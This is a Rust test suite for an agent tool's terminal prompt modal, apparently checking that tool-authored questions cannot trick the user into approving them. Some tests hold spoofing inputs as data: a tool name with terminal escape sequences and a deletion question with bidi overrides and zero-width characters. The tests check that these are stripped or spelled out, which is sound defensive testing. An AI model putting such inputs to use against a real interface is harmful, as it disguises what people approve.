    let asker = wrapping_tool_confirm(&mut harness);
    let mut presses = 0;
    while !harness.draw().contains("step 20") {
        assert!(presses < 60, "PgDn never reached the end");
        harness.press(KeyCode::PageDown);
        presses += 1;
    }
    harness.resize(40, 12);
    let rendered = harness.draw();
    assert!(line_marker(&rendered).is_some(), "{rendered}");
    assert!(rendered.contains("y = yes"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// A frame too short for status, modal and footer squeezes the
/// question below the rows its cap promised; the rows it actually
/// received decide, so nothing approves it until the terminal grows.
#[test]
fn a_question_squeezed_by_a_tiny_frame_cannot_be_approved() {
    let mut harness = Harness::standalone(40, 5);
    harness.app.begin_turn("clean up", false);
    let question = "line 1 of the question\nline 2 of the question\nline 3 of the question";
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, question, Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    harness.draw();
    let given = harness.app.question_area.expect("the modal was drawn");
    assert!(given.height < 3, "{given:?}");
    harness.clock.advance(debug_timing::hotkey_idle());
    for key in [KeyCode::Char('y'), KeyCode::Char('a'), KeyCode::Enter] {
        assert_eq!(harness.press(key), None);
        assert_eq!(
            harness.app.prompts.len(),
            1,
            "{key:?} answered a squeezed question"
        );
    }
    assert!(!asker.is_finished());

    harness.resize(40, 24);
    let rendered = harness.draw();
    assert!(rendered.contains("line 3 of the question"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

/// The `<tool> asks:` row is the only sign a tool, not Coyote, is
/// asking, so on the smallest frames a tool's question is either
/// drawn with that row or cannot be answered.
#[test]
fn a_tool_question_is_never_answerable_without_its_origin_row() {
    for height in 3..=6 {
        for action in [PromptAction::Confirm, PromptAction::Password] {
            let mut harness = Harness::standalone(40, height);
            harness.app.begin_turn("clean up", false);
            let req = PromptRequest {
                tool: Some("ask_x7x".to_string()),
                ..PromptRequest::new(action, "Go on?", Origin::detached())
            };
            let asker = ask_on_a_thread(&mut harness, req);
            let rendered = harness.draw();
            let labelled = rendered.contains("ask_x7x asks:");
            harness.clock.advance(debug_timing::hotkey_idle());
            let keys: &[KeyCode] = match action {
                PromptAction::Confirm => &[KeyCode::Char('y')],
                _ => &[KeyCode::Char('p'), KeyCode::Enter],
            };
            for key in keys {
                harness.press(*key);
            }
            let answered = harness.app.prompts.is_empty();
            assert!(
                labelled || !answered,
                "40x{height} {action:?} was answered with no origin row:\n{rendered}"
            );
            assert!(
                labelled
                    || !["y = yes", "Enter = answer", "Enter = choose"]
                        .iter()
                        .any(|offer| rendered.contains(offer)),
                "40x{height} {action:?} offered answers with no origin row:\n{rendered}"
            );
            if !answered {
                harness.press(KeyCode::Esc);
            }
            asker.join().unwrap().unwrap();
        }
    }
}

/// The tool name is drawn as plain text, like the question, so a
/// name cannot carry terminal escapes onto the origin row.
#[test]
fn a_tool_name_is_drawn_without_escape_sequences() {
    let mut harness = Harness::standalone(60, 20);
    harness.app.begin_turn("clean up", false);
    let req = PromptRequest {
        tool: Some("\u{1b}]0;title-x7x\u{7}ask_\u{1b}[2Jx7x".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, "Go on?", Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let rendered = harness.draw();
    assert!(rendered.contains("ask_x7x asks:"), "{rendered}");
    assert!(!rendered.contains("title-x7x"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A tool-authored question carrying bidi overrides and zero-width
/// characters reaches the modal with each one spelled out, so none of
/// them can reorder or hide what the user approves.
#[test]
fn a_question_with_format_characters_shows_them_spelled_out() {
    let mut harness = Harness::standalone(100, 20);
    harness.app.begin_turn("remove it", false);
    let req = tool_line_confirm(
        "fs_rm",
        "Delete \u{202E}txt.safe\u{202C} \u{200B}k7m\u{200F}\u{FEFF}?",
    );
    let asker = ask_on_a_thread(&mut harness, req);
    let rendered = harness.draw();
    assert!(
        rendered.contains("Delete \\u{202e}txt.safe\\u{202c} \\u{200b}k7m\\u{200f}\\u{feff}?"),
        "{rendered}"
    );
    for hidden in ['\u{202E}', '\u{202C}', '\u{200B}', '\u{200F}', '\u{FEFF}'] {
        assert!(
            !rendered.contains(hidden),
            "{hidden:?} reached the frame:\n{rendered}"
        );
    }
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Esc), None);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A tool-controlled path in the question is shown whole: on 40 columns
/// a 300-character path wraps over several rows and every character of
/// it is on screen before `y` can approve it.
#[test]
fn a_long_path_in_the_confirm_question_is_shown_whole() {
    let mut harness = Harness::standalone(40, 20);
    harness.app.begin_turn("remove it", false);
    let path = format!(
        "/tmp/{}/{}/{}",
        "a".repeat(100),
        "b".repeat(100),
        "c".repeat(93)
    );
    assert_eq!(path.len(), 300);
    let question = format!("Remove '{path}'?");
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, &question, Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);

    let rendered = harness.draw();
    insta::assert_snapshot!("long_path_confirm_40x20", &rendered);
    assert!(
        squeezed(&rendered).contains(&squeezed(&question)),
        "{rendered}"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Char('y')), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Confirmed(true)
    );
}

fn escalate(
    queue: &crate::supervisor::escalation::EscalationQueue,
    options: Option<Vec<String>>,
) -> tokio::sync::oneshot::Receiver<String> {
    let (reply_tx, reply_rx) = tokio::sync::oneshot::channel();
    queue.submit(crate::supervisor::escalation::EscalationRequest {
        id: "esc_x7x".to_string(),
        from_agent_id: "agent-x7x".to_string(),
        from_agent_name: "reviewer".to_string(),
        question: "[select] Which branch? x7x".to_string(),
        options,
        reply_tx,
    });
    reply_rx
}

/// Enter on a question's row asks it in the prompt modal, a list
/// over the agent's options; the choice reaches the waiting agent
/// through `reply_escalation`. Esc on the modal leaves it waiting.
#[test]
#[serial]
fn enter_on_a_question_answers_it_through_the_modal() {
    let mut ctx = chat_ctx();
    let queue = ctx.ensure_root_escalation_queue();
    let mut reply = escalate(&queue, Some(vec!["main".to_string(), "dev".to_string()]));
    let mut harness = Harness::for_ctx(&ctx);
    harness.app.sync_from_ctx(&mut ctx);

    harness.app.handle_key(alt(KeyCode::Char('t')));
    let frame = harness.draw();
    assert!(frame.contains("Which branch? x7x"), "{frame}");
    assert!(!frame.contains("[select]"), "{frame}");
    harness.press(KeyCode::Enter);
    let frame = harness.draw();
    assert_welcome_snapshot("escalation_modal_80x24", &frame);
    assert_eq!(
        harness.app.prompts.front().map(PendingPrompt::kind),
        Some(ModalKind::Select {
            custom_field_open: false
        })
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Esc);
    assert!(queue.has_pending(), "Esc answered the question");
    assert!(reply.try_recv().is_err());

    harness.app.handle_key(alt(KeyCode::Char('t')));
    harness.draw();
    harness.press(KeyCode::Enter);
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.app.handle_key(ctrl(KeyCode::Char('c')));
    harness.draw();
    assert!(queue.has_pending(), "Ctrl-C answered the question");
    assert!(reply.try_recv().is_err());

    harness.app.handle_key(alt(KeyCode::Char('t')));
    harness.draw();
    harness.press(KeyCode::Enter);
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Down);
    harness.press(KeyCode::Enter);
    assert_eq!(reply.try_recv().as_deref(), Ok("dev"));
    assert!(!queue.has_pending());
}

#[test]
#[serial]
fn a_question_without_options_takes_typed_text() {
    let mut ctx = chat_ctx();
    let queue = ctx.ensure_root_escalation_queue();
    let mut reply = escalate(&queue, None);
    let mut harness = Harness::for_ctx(&ctx);
    harness.app.sync_from_ctx(&mut ctx);
    harness.app.handle_key(alt(KeyCode::Char('t')));
    harness.draw();
    harness.press(KeyCode::Enter);
    assert_eq!(
        harness.app.prompts.front().map(PendingPrompt::kind),
        Some(ModalKind::Input)
    );
    harness.type_text("release");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Enter);
    assert_eq!(reply.try_recv().as_deref(), Ok("release"));
}

/// An asker that stops waiting while its question is open in the
/// modal gets no answer, and the transcript says the reply was lost.
#[test]
#[serial]
fn answering_a_question_whose_asker_is_gone_shows_a_warning() {
    let mut ctx = chat_ctx();
    let queue = ctx.ensure_root_escalation_queue();
    let reply = escalate(&queue, None);
    let mut harness = Harness::for_ctx(&ctx);
    harness.app.sync_from_ctx(&mut ctx);
    harness.app.handle_key(alt(KeyCode::Char('t')));
    harness.draw();
    harness.press(KeyCode::Enter);
    drop(reply);
    harness.type_text("release");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Enter);
    assert!(matches!(
        harness.app.transcript.cells().last(),
        Some(Cell::Notice { kind: NoticeKind::ToolWarning, text, .. })
            if text == "The reply was not delivered: agent 'reviewer' stopped waiting on escalation 'esc_x7x'"
    ));
}

/// The `[kind] ` an agent's user tool puts in front of an escalated
/// question names the modal, and the question is shown without it.
#[test]
fn an_escalated_questions_kind_prefix_picks_the_modal() {
    assert_eq!(
        escalation_kind("[checkbox] Which files?"),
        (Some(PromptAction::Checkbox), "Which files?")
    );
    assert_eq!(
        escalation_kind("[confirm] Ship it?"),
        (Some(PromptAction::Confirm), "Ship it?")
    );
    assert_eq!(escalation_kind("[later] plain"), (None, "[later] plain"));
}

/// A confirm escalation asks with the confirm modal and relays `yes`,
/// the way the answer is published everywhere else.
#[test]
#[serial]
fn a_confirm_escalation_relays_yes() {
    let mut ctx = chat_ctx();
    let queue = ctx.ensure_root_escalation_queue();
    let (reply_tx, mut reply) = tokio::sync::oneshot::channel();
    queue.submit(crate::supervisor::escalation::EscalationRequest {
        id: "esc_c4f".to_string(),
        from_agent_id: "agent-c4f".to_string(),
        from_agent_name: "reviewer".to_string(),
        question: "[confirm] Ship it? c4f".to_string(),
        options: None,
        reply_tx,
    });
    let mut harness = Harness::for_ctx(&ctx);
    harness.app.sync_from_ctx(&mut ctx);
    harness.app.handle_key(alt(KeyCode::Char('t')));
    harness.draw();
    harness.press(KeyCode::Enter);
    assert!(matches!(
        harness.app.prompts.front().map(PendingPrompt::kind),
        Some(ModalKind::Confirm { .. })
    ));
    let frame = harness.draw();
    assert!(frame.contains("Ship it? c4f"), "{frame}");
    assert!(!frame.contains("[confirm]"), "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Char('y'));
    assert_eq!(reply.try_recv().as_deref(), Ok("yes"));
}

/// The rows of the last frame from the first starting with `first` to
/// the first after it starting with `last`, both included.
fn box_rows(harness: &Harness, first: &str, last: &str) -> (u16, u16) {
    let top = screen_row(harness, first);
    let height = harness.terminal.backend().buffer().area.height;
    let bottom = (top..height)
        .find(|y| row_text(harness, *y).starts_with(last))
        .unwrap_or_else(|| panic!("no row starts with {last:?} under {first:?}"));
    (top, bottom)
}

/// Every kind of question is drawn in the composer's box: a rule over
/// its first row and one under its last, the key legend below the box.
/// The draft is out of sight while the question is up and back once it
/// is cancelled.
#[test]
fn every_question_kind_draws_between_the_box_rules_and_hides_the_draft() {
    let rule = ratatui::symbols::line::HORIZONTAL.repeat(80);
    let label = crate::tui::theme::YOUR_TURN_LABEL;
    let labelled_rule = format!(
        "{}{label}",
        ratatui::symbols::line::HORIZONTAL.repeat(80 - label.len())
    );
    let requests = [
        (confirm_request(None), "Proceed? tui-x7x", "y = yes"),
        (
            confirm_request(Some("fs_write")),
            "fs_write asks:",
            "y = yes",
        ),
        (
            PromptRequest::new(PromptAction::Input, "Name? b4x", Origin::detached()),
            "Name? b4x",
            "Enter = answer",
        ),
        (
            PromptRequest::new(PromptAction::Password, "Token? b4x", Origin::detached()),
            "Token? b4x",
            "Enter = answer",
        ),
        (
            list_request(PromptAction::Select, None),
            "Pick one q9d-s",
            "Up/Down = move",
        ),
        (
            list_request(PromptAction::Checkbox, None),
            "Pick one q9d-s",
            "Space = tick",
        ),
    ];
    for (req, first, hint) in requests {
        let mut harness = Harness::standalone(80, 24);
        harness.type_text("draft-z9q");
        let asker = ask_on_a_thread(&mut harness, req);
        let frame = harness.draw();
        assert!(!frame.contains("draft-z9q"), "{first}: {frame}");
        let (top, legend) = box_rows(&harness, first, hint);
        assert_eq!(
            row_text(&harness, top - 1),
            labelled_rule,
            "{first}: {frame}"
        );
        assert_eq!(row_text(&harness, legend - 1), rule, "{first}: {frame}");
        assert!(
            (top..legend - 1).all(|y| row_text(&harness, y) != rule),
            "{first}: a rule inside the box\n{frame}"
        );

        assert_eq!(harness.press(KeyCode::Esc), None);
        assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
        let frame = harness.draw();
        assert!(frame.contains("draft-z9q"), "{first}: {frame}");
        assert_eq!(harness.app.composer_text(), "draft-z9q");
    }
}

/// The question takes the question colour, the options are plain and
/// the option under the cursor is bold and in the highlight colour, so
/// it is told apart by more than bold. `NO_COLOR` keeps only the bold.
#[test]
fn the_question_and_the_highlighted_option_have_colours_of_their_own() {
    for no_color in [false, true] {
        let mut harness = Harness::standalone(80, 24);
        harness.app.set_no_color(no_color);
        let _asker = ask_on_a_thread(&mut harness, list_request(PromptAction::Select, None));
        harness.press(KeyCode::Down);
        harness.draw();
        let question = style_at(&harness, "Pick one q9d-s");
        let plain = style_at(&harness, "  alpha");
        let marked = style_at(&harness, "> beta");
        assert!(marked.1.contains(Modifier::BOLD), "{no_color}");
        assert!(!plain.1.contains(Modifier::BOLD), "{no_color}");
        assert_eq!(plain.0, Color::Reset, "{no_color}");
        if no_color {
            assert_eq!((question.0, marked.0), (Color::Reset, Color::Reset));
        } else {
            assert_eq!(
                question.0,
                Color::Yellow,
                "the REPL question colour with no theme"
            );
            assert_ne!(marked.0, Color::Reset);
            assert_ne!(marked.0, question.0);
            assert_ne!(question.0, Color::Reset);
        }
        harness.press(KeyCode::Esc);
    }
}

/// An option wider than the box wraps under its own text, every word
/// of it on screen, and all its rows take the highlight when it is
/// under the cursor.
#[test]
fn a_long_option_wraps_under_its_text() {
    let mut harness = Harness::standalone(40, 24);
    let long = "a rather long option that cannot fit on a single forty column row at all";
    let req = PromptRequest {
        options: vec!["short".to_string(), long.to_string()],
        ..PromptRequest::new(PromptAction::Select, "Which? w2r", Origin::detached())
    };
    let _asker = ask_on_a_thread(&mut harness, req);
    harness.press(KeyCode::Down);
    let frame = harness.draw();
    let first = screen_row(&harness, "> a rather long");
    let rows: Vec<String> = (first..first + 2).map(|y| row_text(&harness, y)).collect();
    assert!(
        rows[1].starts_with("  ") && !rows[1].starts_with("   "),
        "{frame}"
    );
    assert!(rows.iter().all(|row| row.trim_end().len() <= 40), "{frame}");
    let joined: Vec<&str> = rows.iter().flat_map(|row| row.split_whitespace()).collect();
    assert_eq!(joined[1..].join(" "), long, "{frame}");
    let buffer = harness.terminal.backend().buffer();
    for y in first..first + 2 {
        assert!(
            buffer[(2, y)].modifier.contains(Modifier::BOLD),
            "row {y} of the marked option is not highlighted\n{frame}"
        );
    }
    assert!(
        row_text(&harness, first + 2).starts_with(&format!("  {CUSTOM_CHOICE_ROW}")),
        "{frame}"
    );
    assert!(!buffer[(2, first + 2)].modifier.contains(Modifier::BOLD));
    harness.press(KeyCode::Esc);
}

/// The free-text answer behind "Other" wraps as the composer does, the
/// box growing to show all of it.
#[test]
fn the_other_field_wraps_its_text() {
    let mut harness = Harness::standalone(40, 24);
    let asker = ask_on_a_thread(&mut harness, list_request(PromptAction::Select, None));
    harness.clock.advance(debug_timing::hotkey_idle());
    for _ in 0..3 {
        harness.press(KeyCode::Down);
    }
    harness.press(KeyCode::Enter);
    let text = "my own answer is longer than one row of this narrow box";
    harness.type_text(text);
    let frame = harness.draw();
    let first = screen_row(&harness, "my own answer");
    let rows: Vec<String> = (first..first + 2).map(|y| row_text(&harness, y)).collect();
    assert_eq!(
        rows.iter()
            .flat_map(|row| row.split_whitespace())
            .collect::<Vec<_>>()
            .join(" "),
        text,
        "{frame}"
    );
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}

/// A long answer grows the field only into rows the question does not
/// need: the question stays whole and Enter still sends the answer.
#[test]
fn a_long_answer_never_cuts_the_question_it_answers() {
    let mut harness = Harness::standalone(80, 24);
    let question = "First line q5f\nsecond line\nthird line\nfourth line q5f";
    let req = PromptRequest {
        origin: Origin {
            agent_id: Some("agent-q5f".to_string()),
            depth: 1,
            node: None,
        },
        ..PromptRequest::new(PromptAction::Input, question, Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let answer = "word ".repeat(200);
    harness.type_text(answer.trim_end());
    let frame = harness.draw();
    for line in question.lines() {
        assert!(frame.contains(line), "{line:?} is cut:\n{frame}");
    }
    assert_eq!(line_marker(&frame), None, "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text(answer.trim_end().to_string())
    );
}

/// Long options wrap into many rows but never into the rows the question
/// needs: the list scrolls and Enter still picks the marked option.
#[test]
fn long_options_never_cut_the_question_they_answer() {
    let mut harness = Harness::standalone(80, 24);
    let question = "First line o7c\nsecond line\nthird line\nfourth line o7c";
    let options: Vec<String> = (0..6)
        .map(|n| format!("option {n} {}", "word ".repeat(40).trim_end()))
        .collect();
    let req = PromptRequest {
        options: options.clone(),
        origin: Origin {
            agent_id: Some("agent-o7c".to_string()),
            depth: 1,
            node: None,
        },
        ..PromptRequest::new(PromptAction::Select, question, Origin::detached())
    };
    let asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    for line in question.lines() {
        assert!(frame.contains(line), "{line:?} is cut:\n{frame}");
    }
    assert_eq!(line_marker(&frame), None, "{frame}");
    harness.clock.advance(debug_timing::hotkey_idle());
    assert_eq!(harness.press(KeyCode::Enter), None);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Selected(options[0].clone())
    );
}

/// Coyote's and an agent's questions are rendered as markdown; a tool's
/// stays plain so every character it asks to approve shows, in the same
/// question colour.
#[test]
fn only_a_question_without_a_tool_is_rendered_as_markdown() {
    let source = "Keep `notes` **now**? m3d";
    let agent = Origin {
        agent_id: Some("agent-m3d".to_string()),
        depth: 1,
        node: None,
    };
    for origin in [Origin::detached(), agent] {
        let mut harness = Harness::standalone(80, 24);
        let expected: Vec<String> = harness
            .app
            .renderer
            .markdown_source(source, 80)
            .iter()
            .map(|line| line.to_string().trim_end().to_string())
            .collect();
        assert_ne!(
            expected[0], source,
            "the renderer left the markdown as it was"
        );
        let req = PromptRequest::new(PromptAction::Confirm, source, origin.clone());
        let _asker = ask_on_a_thread(&mut harness, req);
        let frame = harness.draw();
        let row = screen_row(&harness, expected[0].as_str());
        assert_eq!(
            row_text(&harness, row).trim_end(),
            expected[0],
            "{origin:?}\n{frame}"
        );
        assert!(!frame.contains(source), "{origin:?}\n{frame}");
        harness.press(KeyCode::Esc);
    }

    let mut harness = Harness::standalone(80, 24);
    harness.app.set_no_color(false);
    let req = PromptRequest {
        tool: Some("fs_rm".to_string()),
        ..PromptRequest::new(PromptAction::Confirm, source, Origin::detached())
    };
    let _asker = ask_on_a_thread(&mut harness, req);
    let frame = harness.draw();
    assert!(frame.contains(source), "{frame}");
    assert!(frame.contains("fs_rm asks:"), "{frame}");
    let (colour, _) = style_at(&harness, source);
    assert_eq!(colour, Color::Yellow, "the tool's question is not orange");
    harness.press(KeyCode::Esc);
}

/// A 60-line question of the given kind, asked by a tool under a turn.
fn tall_tool_request(harness: &mut Harness, action: PromptAction) -> Asker {
    harness.app.begin_turn("pick", false);
    let question = (1..=60)
        .map(|n| format!("note {n} of the choice"))
        .collect::<Vec<_>>()
        .join("\n");
    let req = PromptRequest {
        tool: Some("fixture_pick".to_string()),
        options: ["alpha", "beta", "gamma"].map(str::to_string).to_vec(),
        ..PromptRequest::new(action, &question, Origin::detached())
    };
    ask_on_a_thread(harness, req)
}

/// On a tall select the list keeps Up and Down; Shift+Down and PgDn
/// scroll the question, and no choosing key answers until its end has
/// been on screen.
#[test]
fn a_tall_select_keeps_its_arrows_and_answers_once_read() {
    let mut harness = Harness::standalone(80, 16);
    let asker = tall_tool_request(&mut harness, PromptAction::Select);
    let rendered = harness.draw();
    assert!(rendered.contains("lines 1-"), "{rendered}");
    assert!(rendered.contains(" of 60"), "{rendered}");
    for row in ["alpha", "beta", "gamma", CUSTOM_CHOICE_ROW] {
        assert!(
            rendered.contains(row),
            "list row {row:?} is hidden\n{rendered}"
        );
    }

    harness.press(KeyCode::Down);
    let rendered = harness.draw();
    assert!(
        rendered.contains("lines 1-"),
        "Down scrolled the question instead of moving the list\n{rendered}"
    );
    for key in [KeyCode::Char('1'), KeyCode::Enter] {
        harness.clock.advance(debug_timing::hotkey_idle());
        harness.press(key);
        assert_eq!(harness.app.prompts.len(), 1, "{key:?} chose unread");
    }
    assert!(!asker.is_finished());

    harness
        .app
        .handle_key(KeyEvent::new(KeyCode::Down, KeyModifiers::SHIFT));
    let rendered = harness.draw();
    assert!(rendered.contains("lines 2-"), "{rendered}");
    let mut presses = 0;
    while !harness.draw().contains("note 60 of the choice") {
        harness.press(KeyCode::PageDown);
        presses += 1;
        assert!(presses < 60, "PgDn never reached the end");
    }
    let rendered = harness.draw();
    assert!(
        rendered.contains("> beta"),
        "the list scrolled away\n{rendered}"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Char('2'));
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Selected("beta".to_string())
    );
}

/// On a tall checkbox Up and Down move the cursor while the question is
/// unread, Space ticks nothing and Enter sends nothing; once the end has
/// been on screen Space ticks and Enter sends the ticked options.
#[test]
fn a_tall_checkbox_ticks_and_answers_only_once_read() {
    let mut harness = Harness::standalone(80, 16);
    let asker = tall_tool_request(&mut harness, PromptAction::Checkbox);
    let rendered = harness.draw();
    assert!(rendered.contains("lines 1-"), "{rendered}");
    assert!(rendered.contains("> [ ] alpha"), "{rendered}");

    harness.press(KeyCode::Down);
    let rendered = harness.draw();
    assert!(rendered.contains("lines 1-"), "{rendered}");
    assert!(rendered.contains("> [ ] beta"), "{rendered}");
    for key in [KeyCode::Char(' '), KeyCode::Enter] {
        harness.clock.advance(debug_timing::hotkey_idle());
        harness.press(key);
        assert_eq!(harness.app.prompts.len(), 1, "{key:?} answered unread");
    }
    let rendered = harness.draw();
    assert!(
        rendered.contains("> [ ] beta"),
        "Space ticked unread\n{rendered}"
    );
    assert!(!asker.is_finished());

    let mut presses = 0;
    while !harness.draw().contains("note 60 of the choice") {
        harness.press(KeyCode::PageDown);
        presses += 1;
        assert!(presses < 60, "PgDn never reached the end");
    }
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Char(' '));
    let rendered = harness.draw();
    assert!(rendered.contains("> [x] beta"), "{rendered}");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Enter);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Checked(vec!["beta".to_string()])
    );
}

/// On a tall typed question the field takes the typing while the
/// question is unread, Enter does not send, and reading it in full
/// with Ctrl+T, to its end, lets Enter send what was typed.
#[test]
fn a_tall_input_takes_typing_and_sends_once_read_in_the_pager() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_request(&mut harness, PromptAction::Input);
    harness.draw();
    harness.type_text("ab");
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Enter);
    assert_eq!(harness.app.prompts.len(), 1, "Enter sent unread");
    assert!(!asker.is_finished());

    press_ctrl(&mut harness, 't');
    let rendered = harness.draw();
    assert!(rendered.contains("note 1 of the choice"), "{rendered}");
    harness.press(KeyCode::End);
    let rendered = harness.draw();
    assert!(rendered.contains("note 60 of the choice"), "{rendered}");
    harness.press(KeyCode::Char('q'));
    assert!(harness.app.overlay.is_none());
    let rendered = harness.draw();
    assert!(
        rendered.contains("ab"),
        "the typed text was lost\n{rendered}"
    );
    harness.clock.advance(debug_timing::hotkey_idle());
    harness.press(KeyCode::Enter);
    assert_eq!(
        asker.join().unwrap().unwrap(),
        PromptAnswer::Text("ab".to_string())
    );
}

/// The wheel over the transcript, not the question, leaves the
/// question where it is and does not unlock it.
#[test]
fn the_wheel_over_the_transcript_does_not_scroll_a_tall_question() {
    let mut harness = Harness::standalone(80, 12);
    let asker = tall_tool_confirm(&mut harness);
    harness.draw();
    let given = harness.app.question_area.expect("the modal was drawn");
    assert!(given.y > 0, "no transcript row above the question");
    for _ in 0..80 {
        harness.app.handle_input(TermInput::Mouse(MouseEvent {
            kind: MouseEventKind::ScrollDown,
            column: 0,
            row: 0,
            modifiers: KeyModifiers::NONE,
        }));
    }
    let rendered = harness.draw();
    assert!(rendered.contains("lines 1-"), "{rendered}");
    assert_refused(&mut harness, &asker);
    harness.press(KeyCode::Esc);
    assert_eq!(asker.join().unwrap().unwrap(), PromptAnswer::Cancelled);
}
